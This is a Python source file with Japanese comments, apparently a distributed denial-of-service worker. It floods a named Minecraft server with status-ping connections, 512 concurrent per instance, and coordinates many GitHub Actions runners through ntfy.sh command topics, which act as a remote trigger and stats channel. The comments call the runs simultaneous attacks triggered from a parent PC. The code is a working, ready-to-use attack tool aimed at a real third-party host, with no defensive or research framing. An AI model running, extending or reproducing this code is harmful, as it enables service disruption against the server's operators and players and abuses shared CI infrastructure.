# main.py — 24san status-ping ワーカー（GitHub Actions / ntfy 合図 + 合計表示対応・標準ライブラリのみ）
#
#   GitHub Actions : python3 main.py --gha   （環境変数 START / DURATION / WORKERS / LISTEN_MINUTES）
#   ローカル単体    : python3 main.py --now 30
#   常駐待機        : python3 main.py        （ntfy の合図を待ち続ける）
#
# stats は worker ごとに別トピック（STATS_TOPIC-NN）へ送る。
# 1トピックに集中させると ntfy.sh が HTTP 429 (Too Many Requests) を返すため。

import asyncio
import json
import os
import queue
import socket
import struct
import sys
import threading
import time
import urllib.error
import urllib.request

TOPIC = os.environ.get("TOPIC", "24san-fire-7qx2m9fk")
STATS_BASE = os.environ.get("STATS_TOPIC", "24san-stat-7qx2m9fk")
CONTROL = "https://ntfy.sh"
TARGET_HOST = "play.nishisaba.jp"
TARGET_PORT = 25565
TIMEOUT = 4.0
STATUS_PROTOCOL = 770
WORKERS = int(os.environ.get("WORKERS", "512") or "512")
STATS_EVERY = float(os.environ.get("STATS_EVERY", "15") or "15")
RUN_ID = os.environ.get("GITHUB_RUN_ID", "local")
WORKER_ENV = os.environ.get("WORKER") or ""
STATS_TOPIC = (STATS_BASE + "-" + WORKER_ENV.zfill(2)) if WORKER_ENV else STATS_BASE


def _fork_name():
    if WORKER_ENV:
        return "gha-" + WORKER_ENV.zfill(2)
    base = os.environ.get("REPL_SLUG") or os.environ.get("REPL_ID") or socket.gethostname()
    return base[:12] + "/" + str(os.getpid())


FORK = _fork_name()
commands = queue.Queue()


def log(msg):
    print(time.strftime("[%H:%M:%S]"), "[" + FORK + "]", msg, flush=True)


def summary(line):
    p = os.environ.get("GITHUB_STEP_SUMMARY")
    if not p:
        return
    try:
        with open(p, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except Exception:
        pass


def varint(n):
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            return bytes(out)


def mc_str(s):
    b = s.encode("utf-8")
    return varint(len(b)) + b


def build_ping_packet():
    body = (
        b"\x00"
        + varint(STATUS_PROTOCOL)
        + mc_str(TARGET_HOST)
        + struct.pack(">H", TARGET_PORT)
        + varint(1)
    )
    return varint(len(body)) + body + b"\x01\x00"


PING = build_ping_packet()


def resolve_ip():
    try:
        return socket.getaddrinfo(TARGET_HOST, TARGET_PORT, socket.AF_INET, socket.SOCK_STREAM)[0][4][0]
    except Exception:
        return TARGET_HOST


def new_stats():
    return {"sent": 0, "ok": 0, "err": 0, "connected": 0, "kinds": {}}


def bump(stats, key):
    stats["kinds"][key] = stats["kinds"].get(key, 0) + 1


def kinds_str(stats, n=4):
    return " ".join("%s=%d" % kv for kv in sorted(stats["kinds"].items(), key=lambda kv: -kv[1])[:n])


def publish_stats(phase, elapsed, stats, final=False, retries=2):
    """親PCの totals.py 向けに、この worker の集計を ntfy の stats トピックへ送る（429 なら少し待って再試行）"""
    msg = {
        "run": RUN_ID,
        "worker": FORK,
        "phase": phase,
        "elapsed": round(float(elapsed), 1),
        "sent": stats["sent"],
        "connected": stats.get("connected", 0),
        "ok": stats["ok"],
        "err": stats["err"],
        "kinds": stats.get("kinds", {}),
        "final": bool(final),
        "ts": int(time.time()),
    }
    data = json.dumps(msg, separators=(",", ":"), ensure_ascii=False).encode("utf-8")
    for attempt in range(retries + 1):
        try:
            req = urllib.request.Request(
                "%s/%s" % (CONTROL, STATS_TOPIC),
                data=data,
                headers={"User-Agent": "24san-worker-stats", "Content-Type": "text/plain; charset=utf-8"},
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=5) as r:
                r.read()
            return True
        except urllib.error.HTTPError as e:
            if e.code == 429 and attempt < retries:
                time.sleep(1.2 + attempt)
                continue
            log("stats publish失敗 (%s): %s" % (phase, e))
            return False
        except Exception as e:
            log("stats publish失敗 (%s): %s" % (phase, e))
            return False


async def ping_once(ip, stats):
    stats["sent"] += 1
    try:
        reader, writer = await asyncio.wait_for(asyncio.open_connection(ip, TARGET_PORT), TIMEOUT)
    except Exception as e:
        stats["err"] += 1
        bump(stats, "connect:" + type(e).__name__)
        return
    stats["connected"] += 1
    try:
        writer.write(PING)
        await writer.drain()
        data = b""
        while len(data) < 64:
            chunk = await asyncio.wait_for(reader.read(64 - len(data)), TIMEOUT)
            if not chunk:
                break
            data += chunk
        if len(data) >= 64:
            stats["ok"] += 1
        else:
            stats["err"] += 1
            bump(stats, "read:empty" if not data else "read:%dB" % len(data))
    except Exception as e:
        stats["err"] += 1
        bump(stats, "read:" + type(e).__name__)
    finally:
        try:
            writer.transport.abort()
        except Exception:
            pass


async def worker(deadline, stats, ip):
    while time.time() < deadline:
        await ping_once(ip, stats)


async def strike(start, duration):
    workers = WORKERS
    delay = start - time.time()
    if delay > 0:
        log("合図: 開始まで %.1f 秒待機" % delay)
        await asyncio.sleep(delay)
    else:
        log("合図: 開始時刻を %.1f 秒過ぎているので即開始" % (-delay))
        start = time.time()
    deadline = start + duration
    ip = resolve_ip()
    stats = new_stats()

    # 本番の前に1本ずつ3回だけ撃って、そもそも届くのかを確認する
    probe = new_stats()
    for _ in range(3):
        await ping_once(ip, probe)
        await asyncio.sleep(0.3)
    log("事前probe(1本ずつ×3): ok=%d err=%d %s" % (probe["ok"], probe["err"], kinds_str(probe)))

    log("=== 開始: %s(%s):%d / %.0f 秒 / 同時 %d 接続 ===" % (TARGET_HOST, ip, TARGET_PORT, duration, workers))
    t0 = time.time()
    await asyncio.to_thread(publish_stats, "strike", 0.0, stats)
    last_pub = t0
    tasks = [asyncio.create_task(worker(deadline, stats, ip)) for _ in range(workers)]
    last_at, last_sent = t0, 0
    while time.time() < deadline:
        await asyncio.sleep(min(1.0, max(0.05, deadline - time.time())))
        now = time.time()
        if now - last_at >= 5 or now >= deadline:
            dt = max(0.001, now - last_at)
            ds = stats["sent"] - last_sent
            log("  %4.0fs  送信 %d (%5.0f/s) 接続 %d 成功 %d 失敗 %d  %s" % (
                now - t0, stats["sent"], ds / dt, stats["connected"], stats["ok"], stats["err"], kinds_str(stats)))
            last_at, last_sent = now, stats["sent"]
        if now - last_pub >= STATS_EVERY:
            last_pub = now
            await asyncio.to_thread(publish_stats, "strike", now - t0, stats)
    await asyncio.gather(*tasks, return_exceptions=True)
    el = max(0.001, time.time() - t0)
    log("=== 終了: %.0f 秒 / 送信 %d (%.0f/s) / 接続 %d / 成功 %d / 失敗 %d ===" % (
        el, stats["sent"], stats["sent"] / el, stats["connected"], stats["ok"], stats["err"]))
    if stats["kinds"]:
        log("エラー内訳: " + kinds_str(stats, 8))
    summary("- [%s] 送信 %d / 接続 %d / 成功 %d / 失敗 %d (%.0f 秒)" % (
        FORK, stats["sent"], stats["connected"], stats["ok"], stats["err"], el))
    await asyncio.to_thread(publish_stats, "final", el, stats, True)
    # 待機に戻ったことを親PCに伝える（合計画面が緑の「準備OK」に戻る）
    await asyncio.to_thread(publish_stats, "ready", el, stats, False, 1)


def watch_control():
    since = int(time.time()) - 3
    while True:
        try:
            url = "%s/%s/json?since=%d" % (CONTROL, TOPIC, since)
            req = urllib.request.Request(url, headers={"User-Agent": "24san-fork"})
            with urllib.request.urlopen(req, timeout=300) as resp:
                for raw in resp:
                    line = raw.decode("utf-8", "replace").strip()
                    if not line.startswith("{"):
                        continue
                    try:
                        m = json.loads(line)
                    except Exception:
                        continue
                    if m.get("event") != "message":
                        continue
                    since = max(since, int(m.get("time", since)))
                    commands.put(m)
        except Exception as e:
            log("制御ストリームが切れました: %s → 2 秒後に再接続" % e)
            time.sleep(2)


async def listen_loop(end_ts, seen):
    while time.time() < end_ts:
        wait_s = min(5.0, max(0.2, end_ts - time.time()))
        try:
            m = await asyncio.to_thread(commands.get, True, wait_s)
        except queue.Empty:
            continue
        mid = m.get("id")
        if mid in seen:
            continue
        seen.add(mid)
        try:
            cmd = json.loads(m.get("message", ""))
            start = float(cmd["start"])
            duration = float(cmd.get("duration", 60))
        except Exception:
            continue
        if start + duration < time.time() - 2:
            log("古い合図なのでスキップ")
            continue
        await strike(start, duration)


async def gha_main():
    start = float(os.environ.get("START") or 0)
    duration = float(os.environ.get("DURATION") or 0)
    listen_minutes = float(os.environ.get("LISTEN_MINUTES") or 330)
    listen_minutes = max(0.0, min(listen_minutes, 350.0))
    end_ts = time.time() + listen_minutes * 60
    log("起動: worker=%s / 同時 %d 接続 / 待受 %.0f 分 / topic=%s / stats=%s" % (
        FORK, WORKERS, listen_minutes, TOPIC, STATS_TOPIC))

    threading.Thread(target=watch_control, daemon=True).start()
    await asyncio.to_thread(publish_stats, "ready", 0.0, new_stats(), False)

    if duration >= 5:
        if start <= 0:
            start = time.time() + 5
        while time.time() < start:
            await asyncio.sleep(min(30.0, max(0.2, start - time.time())))
        await strike(start, duration)
    else:
        log("最初の一斉攻撃はなし（待機のみ）")

    if time.time() < end_ts:
        log("待機中: 親PCからの合図を待ちます（残り %.0f 分）" % ((end_ts - time.time()) / 60.0))
        await listen_loop(end_ts, set())
    await asyncio.to_thread(publish_stats, "bye", 0.0, new_stats(), True)
    log("待受時間が終了しました")


async def main():
    args = sys.argv[1:]
    if args and args[0] == "--gha":
        await gha_main()
        return
    if args and args[0] == "--now":
        dur = float(args[1]) if len(args) > 1 else 30.0
        await strike(time.time(), dur)
        return
    threading.Thread(target=watch_control, daemon=True).start()
    await asyncio.to_thread(publish_stats, "ready", 0.0, new_stats(), False)
    log("待機中: 親PCからの合図を待ちます (topic=%s / workers=%d / target=%s:%d)" % (TOPIC, WORKERS, TARGET_HOST, TARGET_PORT))
    await listen_loop(float("inf"), set())


if __name__ == "__main__":
    asyncio.run(main())
